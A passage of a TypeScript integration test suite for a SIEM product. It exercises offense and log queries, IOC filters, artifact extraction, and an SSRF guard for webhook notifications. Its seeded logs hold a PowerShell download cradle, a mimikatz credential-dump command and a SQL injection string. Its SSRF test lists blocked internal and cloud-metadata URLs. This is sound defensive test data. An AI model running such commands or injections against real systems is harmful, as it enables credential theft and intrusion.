/**
 * ExSIEM Feature Integration Tests
 *
 * Validates production-readiness of:
 *   1. Offense search — including AI-generated offenses from rule firing
 *   2. Log search (ExQL engine) — keyword, filters, aggregation, shortcuts
 *   3. IOC search — type/severity filters, counts
 *   4. Artifact creation & lifecycle — auto-extraction, manual creation
 *   5. Integration notification routing — provider dispatch logic
 *   6. Dashboard data aggregation — stats, AI insights, system metrics
 *
 * Run: DATABASE_URL=... npx tsx scripts/dev/test-features-integration.ts
 */

import { db } from "../../server/db.js";
import {
  offenses, alerts, correlationRules, offenseArtifacts,
  iocEntries, securityLogs, integrationConnectors, tenants,
} from "../../shared/schema.js";
import { eq, and, desc, sql, ilike } from "drizzle-orm";
import { executeExQL } from "../../server/exqlEngine.js";
import {
  sendSlackNotification, sendDiscordNotification, sendTeamsNotification,
  sendEmailNotification, sendPagerDutyNotification, sendOpsGenieNotification,
  sendJiraNotification, sendServiceNowNotification,
  isAllowedWebhookUrl, sendNotificationToAllIntegrations,
} from "../../server/integrationService.js";
import { investigate } from "../../server/agenticAI.js";
import { parseLogLine } from "../../server/logParsers.js";
import { OUT_OF_BOX_RULES } from "../../server/outOfBoxRules.js";

// ── Colour helpers ────────────────────────────────────────────────────────────

const GREEN  = "\x1b[32m";
const RED    = "\x1b[31m";
const YELLOW = "\x1b[33m";
const CYAN   = "\x1b[36m";
const RESET  = "\x1b[0m";
const BOLD   = "\x1b[1m";

// ── Test harness ──────────────────────────────────────────────────────────────

interface TestResult { label: string; pass: boolean; note?: string; }
const results: TestResult[] = [];

function pass(label: string, note?: string) {
  results.push({ label, pass: true, note });
  console.log(`  ${GREEN}✅${RESET} ${label}${note ? `  ${YELLOW}(${note})${RESET}` : ""}`);
}
function fail(label: string, note?: string) {
  results.push({ label, pass: false, note });
  console.log(`  ${RED}❌${RESET} ${label}${note ? `  ${RED}(${note})${RESET}` : ""}`);
}
function section(title: string) {
  console.log(`\n${BOLD}${CYAN}══ ${title} ══${RESET}`);
}

// ── Shared test tenant ────────────────────────────────────────────────────────

const TEST_TENANT = "test-tenant-features-001";
const createdIds: { table: string; id: string }[] = [];

async function ensureTenant(): Promise<void> {
  const existing = await db.select().from(tenants).where(eq(tenants.id, TEST_TENANT)).limit(1);
  if (existing.length === 0) {
    await db.insert(tenants).values({
      id: TEST_TENANT,
      name: "Feature Test Tenant",
      slug: "feature-test-001",
      plan: "enterprise",
      emailEnabled: false,
      alertThreshold: "medium",
      autoOffenseThreshold: 8.0,
      contactEmail: "test@example.com",
    } as any);
  }
}

async function cleanup(): Promise<void> {
  // Delete in reverse dependency order
  for (const { table, id } of [...createdIds].reverse()) {
    try {
      if (table === "offenses")           await db.execute(sql`DELETE FROM offenses WHERE id = ${id}`);
      if (table === "alerts")             await db.execute(sql`DELETE FROM alerts WHERE id = ${id}`);
      if (table === "offense_artifacts")  await db.execute(sql`DELETE FROM offense_artifacts WHERE id = ${id}`);
      if (table === "security_logs")      await db.execute(sql`DELETE FROM security_logs WHERE id = ${id}`);
      if (table === "ioc_entries")        await db.execute(sql`DELETE FROM ioc_entries WHERE id = ${id}`);
      if (table === "correlation_rules")  await db.execute(sql`DELETE FROM correlation_rules WHERE id = ${id}`);
      if (table === "integration_connectors") await db.execute(sql`DELETE FROM integration_connectors WHERE id = ${id}`);
    } catch { /* best-effort */ }
  }
  // Remove test tenant data
  await db.execute(sql`DELETE FROM offense_artifacts WHERE offense_id IN (SELECT id FROM offenses WHERE tenant_id = ${TEST_TENANT})`);
  await db.execute(sql`DELETE FROM offenses WHERE tenant_id = ${TEST_TENANT}`);
  await db.execute(sql`DELETE FROM alerts WHERE tenant_id = ${TEST_TENANT}`);
  await db.execute(sql`DELETE FROM security_logs WHERE tenant_id = ${TEST_TENANT}`);
  await db.execute(sql`DELETE FROM ioc_entries WHERE tenant_id = ${TEST_TENANT}`);
  await db.execute(sql`DELETE FROM correlation_rules WHERE tenant_id = ${TEST_TENANT}`);
  await db.execute(sql`DELETE FROM integration_connectors WHERE tenant_id = ${TEST_TENANT}`);
  await db.execute(sql`DELETE FROM tenants WHERE id = ${TEST_TENANT}`);
}

// ═══════════════════════════════════════════════════════════════════════════════
// SECTION 1 — Offense creation & search (including AI-sourced)
// ═══════════════════════════════════════════════════════════════════════════════

async function testOffenses(): Promise<void> {
  section("1. OFFENSES — creation, AI-sourced, ExQL search");

  // 1a. Create a rule-fired offense (source=correlation_engine)
  const [ruleOffense] = await db.insert(offenses).values({
    tenantId: TEST_TENANT,
    title: "Auto: Correlation: SSH Brute Force Attack",
    description: "Rule 'SSH Brute Force Attack' triggered. Source IP: 203.0.113.45",
    severity: "high",
    status: "open",
    source: "correlation_engine",
    category: "Authentication",
    lastUpdated: new Date(),
  } as any).returning();
  createdIds.push({ table: "offenses", id: ruleOffense.id });

  // 1b. Create an AI-analyst offense (source=ai-analyst)
  const [aiOffense] = await db.insert(offenses).values({
    tenantId: TEST_TENANT,
    title: "AI: Lateral Movement via SMB Detected",
    description: "AI analyst detected lateral movement pattern across 3 hosts. Source IP: 10.0.1.50",
    severity: "critical",
    status: "open",
    source: "ai-analyst",
    category: "ai_investigation",
    lastUpdated: new Date(),
  } as any).returning();
  createdIds.push({ table: "offenses", id: aiOffense.id });

  // 1c. Create an auto offense from AI pipeline (source=ai/claude-sonnet-4-6)
  const [modelOffense] = await db.insert(offenses).values({
    tenantId: TEST_TENANT,
    title: "AI: Credential Dumping via Mimikatz",
    description: "MITRE T1003 credential dumping detected. Source IP: 192.168.1.99",
    severity: "critical",
    status: "open",
    source: "ai/claude-sonnet-4-6",
    category: "Credential Access",
    lastUpdated: new Date(),
  } as any).returning();
  createdIds.push({ table: "offenses", id: modelOffense.id });

  // Test: ExQL search — all offenses for tenant
  const allResult = await executeExQL("offenses", TEST_TENANT);
  if (allResult.success && allResult.totalCount >= 3) {
    pass("ExQL: offenses — all 3 offense types returned", `${allResult.totalCount} total`);
  } else {
    fail("ExQL: offenses — expected ≥3 rows", allResult.error || `got ${allResult.totalCount}`);
  }

  // Test: ExQL filter by source=ai-analyst
  const aiSearch = await executeExQL("offenses source=ai-analyst", TEST_TENANT);
  if (aiSearch.success && aiSearch.rows.some(r => r.id === aiOffense.id)) {
    pass("ExQL: offenses source=ai-analyst — AI offense found", `${aiSearch.totalCount} rows`);
  } else {
    fail("ExQL: offenses source=ai-analyst — AI offense NOT found", aiSearch.error || `got ${aiSearch.totalCount}`);
  }

  // Test: ExQL filter by source containing "ai/"
  const modelSearch = await executeExQL("offenses | where source contains ai/", TEST_TENANT);
  if (modelSearch.success && modelSearch.rows.some(r => r.id === modelOffense.id)) {
    pass("ExQL: offenses | where source contains ai/ — model offense found");
  } else {
    fail("ExQL: offenses | where source contains ai/ — not found", modelSearch.error);
  }

  // Test: ExQL filter by severity=critical
  const critSearch = await executeExQL("offenses severity=critical", TEST_TENANT);
  const critIds = critSearch.rows.map(r => r.id);
  if (critSearch.success && critIds.includes(aiOffense.id) && critIds.includes(modelOffense.id)) {
    pass("ExQL: offenses severity=critical — both critical offenses returned", `${critSearch.totalCount} rows`);
  } else {
    fail("ExQL: offenses severity=critical", critSearch.error || `got ${critSearch.totalCount}`);
  }

  // Test: ExQL offense category=ai_investigation
  const catSearch = await executeExQL("offenses | where category contains ai_investigation", TEST_TENANT);
  if (catSearch.success && catSearch.rows.some(r => r.id === aiOffense.id)) {
    pass("ExQL: offenses by category ai_investigation — AI offense found");
  } else {
    fail("ExQL: offenses by category ai_investigation", catSearch.error);
  }

  // Test: ExQL offense search with keyword in description
  const kwSearch = await executeExQL("offenses Mimikatz", TEST_TENANT);
  if (kwSearch.success && kwSearch.rows.some(r => r.id === modelOffense.id)) {
    pass("ExQL: offenses keyword 'Mimikatz' — offense found");
  } else {
    fail("ExQL: offenses keyword 'Mimikatz' — not found", kwSearch.error);
  }

  // Test: ExQL offense sort by riskScore desc
  const sortResult = await executeExQL("offenses | sort riskScore desc", TEST_TENANT);
  if (sortResult.success && sortResult.rows.length >= 3) {
    pass("ExQL: offenses sort by riskScore desc", `${sortResult.rows.length} rows`);
  } else {
    fail("ExQL: offenses sort failed", sortResult.error);
  }

  // Test: ExQL offense count by severity
  const countResult = await executeExQL("offenses | count by severity", TEST_TENANT);
  if (countResult.success && countResult.aggregation) {
    pass("ExQL: offenses count by severity — aggregation works", `groups: ${Object.keys(countResult.aggregation.values).join(", ")}`);
  } else {
    fail("ExQL: offenses count by severity — aggregation failed", countResult.error);
  }
}

// ═══════════════════════════════════════════════════════════════════════════════
// SECTION 2 — Log search (ExQL)
// ═══════════════════════════════════════════════════════════════════════════════

async function testLogSearch(): Promise<void> {
  section("2. LOG SEARCH — ExQL engine (logs, alerts, BLADE, IOCs)");

  // Seed some security logs
  const logEntries = [
    { message: "Failed password for admin from 203.0.113.45 port 54321 ssh2", source: "sshd", level: "error",  category: "authentication", sourceIp: "203.0.113.45" },
    { message: "Accepted publickey for deploy from 10.0.0.5 port 22 ssh2",    source: "sshd", level: "info",   category: "authentication", sourceIp: "10.0.0.5" },
    { message: "mimikatz sekurlsa::logonpasswords credential dump detected",   source: "edr",  level: "critical", category: "malware",      sourceIp: "192.168.1.77" },
    { message: "IEX (New-Object Net.WebClient).DownloadString powershell",     source: "powershell", level: "error", category: "execution", sourceIp: "192.168.1.77" },
    { message: "SELECT * FROM users WHERE id=1 UNION SELECT username,password FROM admin--", source: "nginx", level: "warning", category: "web_attack", sourceIp: "203.0.113.99" },
    { message: "Normal application startup metrics loaded",                    source: "app",  level: "info",   category: "application",   sourceIp: "10.0.0.10" },
  ];
  const seededLogIds: string[] = [];
  for (const entry of logEntries) {
    const [row] = await db.insert(securityLogs).values({
      tenantId: TEST_TENANT, ...entry,
      timestamp: new Date(),
      parserUsed: "test",
    } as any).returning();
    seededLogIds.push(row.id);
    createdIds.push({ table: "security_logs", id: row.id });
  }

  // Test: keyword search
  const kwResult = await executeExQL("mimikatz", TEST_TENANT);
  if (kwResult.success && kwResult.rows.some(r => r.message?.includes("mimikatz"))) {
    pass("ExQL: keyword 'mimikatz' — log found", `${kwResult.totalCount} matches`);
  } else {
    fail("ExQL: keyword 'mimikatz'", kwResult.error || `got ${kwResult.totalCount}`);
  }

  // Test: level=error
  const errorResult = await executeExQL("level=error", TEST_TENANT);
  if (errorResult.success && errorResult.totalCount >= 2) {
    pass("ExQL: level=error — multiple error logs found", `${errorResult.totalCount} matches`);
  } else {
    fail("ExQL: level=error", errorResult.error);
  }

  // Test: ip: shortcut
  const ipResult = await executeExQL("ip:203.0.113.45", TEST_TENANT);
  if (ipResult.success && ipResult.rows.some(r => r.sourceIp === "203.0.113.45")) {
    pass("ExQL: ip:203.0.113.45 shortcut — log found");
  } else {
    fail("ExQL: ip:203.0.113.45 shortcut", ipResult.error);
  }

  // Test: source=sshd
  const srcResult = await executeExQL("source=sshd", TEST_TENANT);
  if (srcResult.success && srcResult.totalCount >= 2) {
    pass("ExQL: source=sshd — both SSH logs found", `${srcResult.totalCount}`);
  } else {
    fail("ExQL: source=sshd", srcResult.error);
  }

  // Test: category=authentication
  const catResult = await executeExQL("category=authentication", TEST_TENANT);
  if (catResult.success && catResult.totalCount >= 2) {
    pass("ExQL: category=authentication — auth logs found", `${catResult.totalCount}`);
  } else {
    fail("ExQL: category=authentication", catResult.error);
  }

  // Test: OR operator
  const orResult = await executeExQL("mimikatz OR powershell", TEST_TENANT);
  if (orResult.success && orResult.totalCount >= 2) {
    pass("ExQL: 'mimikatz OR powershell' — both logs found", `${orResult.totalCount}`);
  } else {
    fail("ExQL: OR operator", orResult.error);
  }

  // Test: time range with keyword (last 1h should include our fresh logs)
  const timeResult = await executeExQL("source=sshd last 1h", TEST_TENANT);
  if (timeResult.success && timeResult.totalCount >= 2) {
    pass("ExQL: source=sshd last 1h — time-filtered logs found", `${timeResult.totalCount}`);
  } else {
    fail("ExQL: time range filter", timeResult.error || `got ${timeResult.totalCount}`);
  }

  // Test: top N aggregation
  const topResult = await executeExQL("level=error | top 5 source", TEST_TENANT);
  if (topResult.success && topResult.aggregation) {
    pass("ExQL: | top 5 source — aggregation returns top sources", `groups: ${Object.keys(topResult.aggregation.values).join(", ")}`);
  } else {
    fail("ExQL: | top 5 source", topResult.error);
  }

  // Test: count by sourceIp
  const countResult = await executeExQL("level=error | count by sourceIp", TEST_TENANT);
  if (countResult.success && countResult.aggregation) {
    pass("ExQL: | count by sourceIp", `${Object.keys(countResult.aggregation.values).length} unique IPs`);
  } else {
    fail("ExQL: | count by sourceIp", countResult.error);
  }

  // Test: dedup + table
  const dedupResult = await executeExQL("category=authentication | dedup sourceIp | table sourceIp,level,source", TEST_TENANT);
  if (dedupResult.success && dedupResult.columns.includes("sourceIp")) {
    pass("ExQL: dedup + table pipe — column selection works");
  } else {
    fail("ExQL: dedup + table", dedupResult.error);
  }

  // Test: timeline sort
  const tlResult = await executeExQL("category=authentication | timeline", TEST_TENANT);
  if (tlResult.success && tlResult.rows.length >= 2) {
    pass("ExQL: | timeline — chronological sort works", `${tlResult.rows.length} rows`);
  } else {
    fail("ExQL: | timeline", tlResult.error);
  }

  // Test: regex filter via where pipe
  const regexResult = await executeExQL(`source=nginx | where message regex "UNION.*SELECT"`, TEST_TENANT);
  if (regexResult.success && regexResult.rows.some(r => r.source === "nginx")) {
    pass("ExQL: | where message regex 'UNION.*SELECT' — SQL injection log found");
  } else {
    fail("ExQL: regex where pipe", regexResult.error);
  }

  // Test: alerts source
  const alertSeed = await db.insert(alerts).values({
    tenantId: TEST_TENANT, title: "Test Alert: SSH Brute Force",
    description: "Multiple SSH failures", severity: "high", status: "new", category: "authentication",
  } as any).returning();
  createdIds.push({ table: "alerts", id: alertSeed[0].id });

  const alertResult = await executeExQL("alerts", TEST_TENANT);
  if (alertResult.success && alertResult.totalCount >= 1) {
    pass("ExQL: alerts source — alert rows returned", `${alertResult.totalCount}`);
  } else {
    fail("ExQL: alerts source", alertResult.error);
  }

  const alertSevResult = await executeExQL("alerts severity=high", TEST_TENANT);
  if (alertSevResult.success && alertSevResult.rows.some(r => r.id === alertSeed[0].id)) {
    pass("ExQL: alerts severity=high — seeded alert found");
  } else {
    fail("ExQL: alerts severity=high", alertSevResult.error);
  }
}

// ═══════════════════════════════════════════════════════════════════════════════
// SECTION 3 — IOC search
// ═══════════════════════════════════════════════════════════════════════════════

async function testIocSearch(): Promise<void> {
  section("3. IOC SEARCH — type/severity filters, count aggregation");

  const iocData = [
    { type: "IP",     value: "203.0.113.45", threatLevel: "high",     source: "manual",    description: "Known C2 server" },
    { type: "IP",     value: "185.220.101.1", threatLevel: "critical", source: "virustotal", description: "Tor exit node" },
    { type: "Domain", value: "evil-c2.ru",    threatLevel: "critical", source: "misp",      description: "DGA domain" },
    { type: "Domain", value: "phishing.example.com", threatLevel: "high", source: "misp",  description: "Phishing site" },
    { type: "Hash",   value: "d41d8cd98f00b204e9800998ecf8427e", threatLevel: "medium", source: "manual", description: "Known malware hash" },
    { type: "Email",  value: "attacker@evil.com", threatLevel: "medium", source: "manual", description: "BEC sender" },
  ];

  for (const ioc of iocData) {
    const [row] = await db.insert(iocEntries).values({
      tenantId: TEST_TENANT, ...ioc, isActive: true,
    } as any).returning();
    createdIds.push({ table: "ioc_entries", id: row.id });
  }

  // Test: list all IOCs
  const allResult = await executeExQL("iocs", TEST_TENANT);
  if (allResult.success && allResult.totalCount >= iocData.length) {
    pass("ExQL: iocs — all IOCs returned", `${allResult.totalCount}`);
  } else {
    fail("ExQL: iocs", allResult.error || `got ${allResult.totalCount}`);
  }

  // Test: filter by type
  const ipResult = await executeExQL("iocs | where type = IP", TEST_TENANT);
  if (ipResult.success && ipResult.rows.every(r => r.type === "IP")) {
    pass("ExQL: iocs | where type = IP", `${ipResult.totalCount} IP IOCs`);
  } else {
    fail("ExQL: iocs | where type = IP", ipResult.error);
  }

  const domainResult = await executeExQL("iocs | where type = Domain", TEST_TENANT);
  if (domainResult.success && domainResult.totalCount >= 2) {
    pass("ExQL: iocs | where type = Domain", `${domainResult.totalCount} domain IOCs`);
  } else {
    fail("ExQL: iocs | where type = Domain", domainResult.error);
  }

  // Test: filter by threatLevel
  const critResult = await executeExQL("iocs | where severity = critical", TEST_TENANT);
  if (critResult.success && critResult.totalCount >= 2) {
    pass("ExQL: iocs | where severity = critical", `${critResult.totalCount} critical IOCs`);
  } else {
    fail("ExQL: iocs | where severity = critical", critResult.error);
  }

  // Test: keyword search in IOC value
  const valResult = await executeExQL("iocs evil-c2", TEST_TENANT);
  if (valResult.success && valResult.rows.some(r => r.value === "evil-c2.ru")) {
    pass("ExQL: iocs keyword 'evil-c2' — domain IOC found");
  } else {
    fail("ExQL: iocs keyword search", valResult.error);
  }

  // Test: count by type
  const countResult = await executeExQL("iocs | count by type", TEST_TENANT);
  if (countResult.success && countResult.aggregation && countResult.aggregation.values["IP"] >= 2) {
    pass("ExQL: iocs | count by type — aggregation works", JSON.stringify(countResult.aggregation.values));
  } else {
    fail("ExQL: iocs count by type", countResult.error);
  }

  // Test: count by threatLevel
  const countByThreat = await executeExQL("iocs | count by threatLevel", TEST_TENANT);
  if (countByThreat.success && countByThreat.aggregation) {
    pass("ExQL: iocs | count by threatLevel", JSON.stringify(countByThreat.aggregation.values));
  } else {
    fail("ExQL: iocs count by threatLevel", countByThreat.error);
  }
}

// ═══════════════════════════════════════════════════════════════════════════════
// SECTION 4 — Artifact creation & lifecycle
// ═══════════════════════════════════════════════════════════════════════════════

async function testArtifacts(): Promise<void> {
  section("4. ARTIFACTS — auto-extraction, manual creation, offense linking");

  // Create a parent offense for artifact tests
  const [parentOffense] = await db.insert(offenses).values({
    tenantId: TEST_TENANT,
    title: "Test Offense for Artifacts",
    description: "Attacker 203.0.113.45 accessed admin at https://corp.com/admin using hash d41d8cd98f00b204e9800998ecf8427e and contacted evil-c2.ru. Email: attacker@evil.com",
    severity: "high", status: "open", source: "test", category: "intrusion", lastUpdated: new Date(),
  } as any).returning();
  createdIds.push({ table: "offenses", id: parentOffense.id });

  // Simulate autoGenerateArtifactsFromOffense logic
  const description = parentOffense.description;
  const extracted: { artifactType: string; value: string }[] = [];

  const ipPattern = /\b(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\b/g;
  const domainPattern = /\b([a-z0-9](?:[a-z0-9\-]{0,61}[a-z0-9])?(?:\.[a-z0-9](?:[a-z0-9\-]{0,61}[a-z0-9])?)+)\b/gi;
  const hashPattern = /\b([a-fA-F0-9]{32}|[a-fA-F0-9]{40}|[a-fA-F0-9]{64})\b/g;
  const emailPattern = /\b([a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,})\b/g;
  const urlPattern = /https?:\/\/[^\s]+/g;

  for (const m of description.matchAll(ipPattern))     extracted.push({ artifactType: "ip_address", value: m[1] });
  for (const m of description.matchAll(emailPattern))  extracted.push({ artifactType: "email",      value: m[1] });
  for (const m of description.matchAll(hashPattern))   extracted.push({ artifactType: "file_hash",  value: m[1] });
  for (const m of description.matchAll(urlPattern))    extracted.push({ artifactType: "url",        value: m[0] });

  const domainExclude = new Set(extracted.map(e => e.value));
  for (const m of description.matchAll(domainPattern)) {
    const d = m[1].toLowerCase();
    if (!domainExclude.has(d) && d.includes(".") && !d.match(/^\d+\.\d+\.\d+\.\d+$/)) {
      extracted.push({ artifactType: "domain", value: d });
    }
  }

  // Insert extracted artifacts
  const artifactIds: string[] = [];
  for (const art of extracted) {
    try {
      const [row] = await db.insert(offenseArtifacts).values({
        offenseId: parentOffense.id, tenantId: TEST_TENANT,
        artifactType: art.artifactType as any, value: art.value,
        source: "auto-extract", confidence: 85, isMalicious: false,
      } as any).returning();
      artifactIds.push(row.id);
      createdIds.push({ table: "offense_artifacts", id: row.id });
    } catch { /* skip duplicates */ }
  }

  const uniqueTypes = [...new Set(extracted.map(e => e.artifactType))];
  if (artifactIds.length >= 3 && uniqueTypes.length >= 3) {
    pass(`Artifact auto-extraction — ${artifactIds.length} artifacts of types: ${uniqueTypes.join(", ")}`);
  } else {
    fail(`Artifact auto-extraction — expected ≥3 types, got ${uniqueTypes.length}`, extracted.map(e => e.artifactType).join(", "));
  }

  // Verify specific artifact types
  const hasIp     = extracted.some(e => e.artifactType === "ip_address");
  const hasEmail  = extracted.some(e => e.artifactType === "email");
  const hasHash   = extracted.some(e => e.artifactType === "file_hash");

  if (hasIp)    pass("Artifact: IP address extracted (203.0.113.45)");
  else          fail("Artifact: IP address NOT extracted");

  if (hasEmail) pass("Artifact: email extracted (attacker@evil.com)");
  else          fail("Artifact: email NOT extracted");

  if (hasHash)  pass("Artifact: file hash extracted (MD5)");
  else          fail("Artifact: file hash NOT extracted");

  // Query artifacts back from DB
  const dbArtifacts = await db.select().from(offenseArtifacts)
    .where(eq(offenseArtifacts.offenseId, parentOffense.id));

  if (dbArtifacts.length >= artifactIds.length) {
    pass(`Artifact DB query — ${dbArtifacts.length} artifacts persisted for offense`);
  } else {
    fail(`Artifact DB query`, `expected ${artifactIds.length}, got ${dbArtifacts.length}`);
  }

  // Manual artifact creation
  const [manualArt] = await db.insert(offenseArtifacts).values({
    offenseId: parentOffense.id, tenantId: TEST_TENANT,
    artifactType: "process",
    value: "C:\\Windows\\Temp\\mimikatz.exe",
    description: "Malicious process observed on endpoint",
    source: "analyst", confidence: 95, isMalicious: true,
  } as any).returning();
  createdIds.push({ table: "offense_artifacts", id: manualArt.id });

  if (manualArt.id && manualArt.isMalicious) {
    pass("Artifact: manual creation with isMalicious=true succeeds");
  } else {
    fail("Artifact: manual creation failed");
  }

  // Verify artifact count after manual add
  const finalArts = await db.select().from(offenseArtifacts)
    .where(eq(offenseArtifacts.offenseId, parentOffense.id));
  if (finalArts.length >= artifactIds.length + 1) {
    pass(`Artifact count: ${finalArts.length} total artifacts on offense`);
  } else {
    fail("Artifact count mismatch after manual add");
  }
}

// ═══════════════════════════════════════════════════════════════════════════════
// SECTION 5 — Integration notification routing
// ═══════════════════════════════════════════════════════════════════════════════

async function testNotifications(): Promise<void> {
  section("5. NOTIFICATIONS — integration routing & SSRF guard");

  const testPayload = {
    title: "Test Alert: Ransomware Detected",
    message: "Critical threat detected on endpoint CORP-PC-01",
    severity: "critical" as const,
    source: "ExSIEM",
    timestamp: new Date().toISOString(),
    sourceIp: "192.168.1.77",
    mitreTechnique: "T1486",
    category: "malware",
    link: "https://exsiem.example.com/offenses/test-123",
  };

  // 5a. SSRF guard checks
  const blockedUrls = [
    "http://localhost/webhook",
    "http://127.0.0.1:8080/notify",
    "http://192.168.1.1/slack",
    "http://10.0.0.1/internal",
    "http://169.254.169.254/latest/meta-data",  // AWS metadata
    "ftp://evil.com/data",                       // non-http scheme
    "http://0x7f000001/",                        // hex notation for 127.0.0.1
  ];
  let ssrfBlocked = 0;
  for (const url of blockedUrls) {
    if (!isAllowedWebhookUrl(url)) ssrfBlocked++;
  }
  if (ssrfBlocked === blockedUrls.length) {
    pass(`SSRF guard: all ${blockedUrls.length} private/local URLs blocked`);
  } else {
    fail(`SSRF guard: only ${ssrfBlocked}/${blockedUrls.length} URLs blocked`);
  }

  // 5b. External public URLs should be allowed
  const allowedUrls = [
    "https://hooks.slack.com/services/T123/B456/xyz",
    "https://discord.com/api/webhooks/123/abc",
    "https://events.pagerduty.com/v2/enqueue",
  ];
  let ssrfAllowed = 0;
  for (const url of allowedUrls) {
    if (isAllowedWebhookUrl(url)) ssrfAllowed++;
  }
  if (ssrfAllowed === allowedUrls.length) {
    pass(`SSRF guard: all ${allowedUrls.length} public URLs allowed`);
  } else {
    fail(`SSRF guard: only ${ssrfAllowed}/${allowedUrls.length} public URLs allowed`);
  }

  // 5c. Integration provider dispatch: SSRF-blocked URLs return clean error
  const slackResult = await sendSlackNotification("http://localhost/webhook", testPayload);
  if (!slackResult.success && slackResult.error?.includes("not allowed")) {
    pass("Slack: SSRF-blocked URL returns error gracefully");
  } else {
    fail("Slack: SSRF block not returning clean error", JSON.stringify(slackResult));
  }

  const discordResult = await sendDiscordNotification("http://127.0.0.1/webhook", testPayload);
  if (!discordResult.success) {
    pass("Discord: SSRF-blocked URL blocked");
  } else {
    fail("Discord: SSRF block failed");
  }

  const teamsResult = await sendTeamsNotification("http://192.168.1.1/webhook", testPayload);
  if (!teamsResult.success) {
    pass("Teams: private IP blocked by SSRF guard");
  } else {
    fail("Teams: SSRF block failed");
  }

  // 5d. Email disabled: without SENDGRID_API_KEY the sender must degrade GRACEFULLY — return an
  // honest success:false with a "not configured" reason, NOT throw and NOT falsely report success
  // (an unconfigured integration reporting success would silently swallow alert notifications).
  const savedKey = process.env.SENDGRID_API_KEY;
  delete process.env.SENDGRID_API_KEY;
  const emailResult = await sendEmailNotification({ from: "alerts@exsiem.io", to: "analyst@corp.com" }, testPayload);
  if (!emailResult.success && /not configured/i.test(emailResult.error ?? "")) {
    pass("Email: disabled without SENDGRID_API_KEY returns an honest failure (not configured), no throw");
  } else {
    fail("Email: unconfigured sender should report success:false with a 'not configured' error", JSON.stringify(emailResult));
  }
  if (savedKey) process.env.SENDGRID_API_KEY = savedKey;

  // 5e. Notification dispatch from DB connectors — no active connectors = empty results
  const noConnectorResults = await sendNotificationToAllIntegrations(TEST_TENANT, testPayload);
  if (Array.isArray(noConnectorResults) && noConnectorResults.length === 0) {
    pass("sendNotificationToAllIntegrations: returns empty array when no connectors configured");
  } else {
    fail("sendNotificationToAllIntegrations: unexpected result", JSON.stringify(noConnectorResults.length));
  }

  // 5f. Add a disabled connector — should be filtered out
  const [disabledConn] = await db.insert(integrationConnectors).values({
    tenantId: TEST_TENANT,
    name: "Disabled Slack",
    connectorType: "notification",
    provider: "slack",
    apiEndpoint: "https://hooks.slack.com/services/fake/fake/fake",
    config: { webhookUrl: "https://hooks.slack.com/services/fake/fake/fake" },
    isEnabled: false,
    status: "inactive",
  } as any).returning();
  createdIds.push({ table: "integration_connectors", id: disabledConn.id });

  const disabledResults = await sendNotificationToAllIntegrations(TEST_TENANT, testPayload);
  if (disabledResults.length === 0) {
    pass("sendNotificationToAllIntegrations: disabled connectors are skipped");
  } else {
    fail("sendNotificationToAllIntegrations: disabled connector was invoked", `got ${disabledResults.length} results`);
  }

  // 5g. Provider-level payload construction (PagerDuty, OpsGenie, Jira, ServiceNow)
  // These will fail at the network level (no real keys) but we verify error handling
  const pgResult = await sendPagerDutyNotification("fake-routing-key", testPayload);
  if (pgResult.provider === "pagerduty") {
    pass("PagerDuty: provider name correct in result (network failure expected without real key)");
  } else {
    fail("PagerDuty: provider name missing in result");
  }

  const ogResult = await sendOpsGenieNotification("fake-api-key", testPayload);
  if (ogResult.provider === "opsgenie") {
    pass("OpsGenie: provider name correct in result");
  } else {
    fail("OpsGenie: provider name missing");
  }

  const jiraResult = await sendJiraNotification({
    instanceUrl: "https://fake.atlassian.net",
    email: "user@corp.com",
    apiToken: "fake-token",
    projectKey: "SEC",
  }, testPayload);
  if (jiraResult.provider === "jira") {
    pass("Jira: provider name correct in result");
  } else {
    fail("Jira: provider name missing");
  }

  const snResult = await sendServiceNowNotification({
    instanceUrl: "https://fake.service-now.com",
    username: "admin",
    password: "password",
  }, testPayload);
  if (snResult.provider === "servicenow") {
    pass("ServiceNow: provider name correct in result");
  } else {
    fail("ServiceNow: provider name missing");
  }
}

// ═══════════════════════════════════════════════════════════════════════════════
// SECTION 6 — Dashboard data
// ═══════════════════════════════════════════════════════════════════════════════

async function testDashboardData(): Promise<void> {
  section("6. DASHBOARD DATA — stats aggregation");

  // 6a. Offense count by severity (dashboard stat)
  const [offenseCounts] = await db.select({
    total:    sql<number>`count(*)::int`,
    critical: sql<number>`count(*) FILTER (WHERE severity = 'critical')::int`,
    high:     sql<number>`count(*) FILTER (WHERE severity = 'high')::int`,
    open:     sql<number>`count(*) FILTER (WHERE status = 'open')::int`,
  }).from(offenses).where(eq(offenses.tenantId, TEST_TENANT));

  if (offenseCounts.total >= 3) {
    pass(`Dashboard: offense stats — total=${offenseCounts.total}, critical=${offenseCounts.critical}, high=${offenseCounts.high}, open=${offenseCounts.open}`);
  } else {
    fail("Dashboard: offense stats — not enough data", `total=${offenseCounts.total}`);
  }

  // 6b. Alert count by status
  const [alertCounts] = await db.select({
    total: sql<number>`count(*)::int`,
    newAlerts: sql<number>`count(*) FILTER (WHERE status = 'new')::int`,
  }).from(alerts).where(eq(alerts.tenantId, TEST_TENANT));

  if (alertCounts.total >= 1) {
    pass(`Dashboard: alert stats — total=${alertCounts.total}, new=${alertCounts.newAlerts}`);
  } else {
    fail("Dashboard: alert stats — no alerts found");
  }

  // 6c. AI-sourced offense detection
  const aiOffenseCount = await db.select({
    count: sql<number>`count(*)::int`,
  }).from(offenses).where(
    and(eq(offenses.tenantId, TEST_TENANT), ilike(offenses.source, "%ai%"))
  );

  if (aiOffenseCount[0].count >= 2) {
    pass(`Dashboard: AI-sourced offense count — ${aiOffenseCount[0].count} AI-generated offenses detected`);
  } else {
    fail("Dashboard: AI-sourced offenses not found", `got ${aiOffenseCount[0].count}`);
  }

  // 6d. IOC counts by type (for threat intel widget)
  const iocByType = await executeExQL("iocs | count by type", TEST_TENANT);
  if (iocByType.success && iocByType.aggregation && Object.keys(iocByType.aggregation.values).length >= 3) {
    pass(`Dashboard: IOC breakdown — ${JSON.stringify(iocByType.aggregation.values)}`);
  } else {
    fail("Dashboard: IOC breakdown", iocByType.error);
  }

  // 6e. Log volume (last 1h)
  const logVolume = await executeExQL("last 1h | count by level", TEST_TENANT);
  if (logVolume.success && logVolume.aggregation) {
    pass(`Dashboard: log volume by level — ${JSON.stringify(logVolume.aggregation.values)}`);
  } else {
    fail("Dashboard: log volume", logVolume.error);
  }

  // 6f. Top attack sources (for threat map widget)
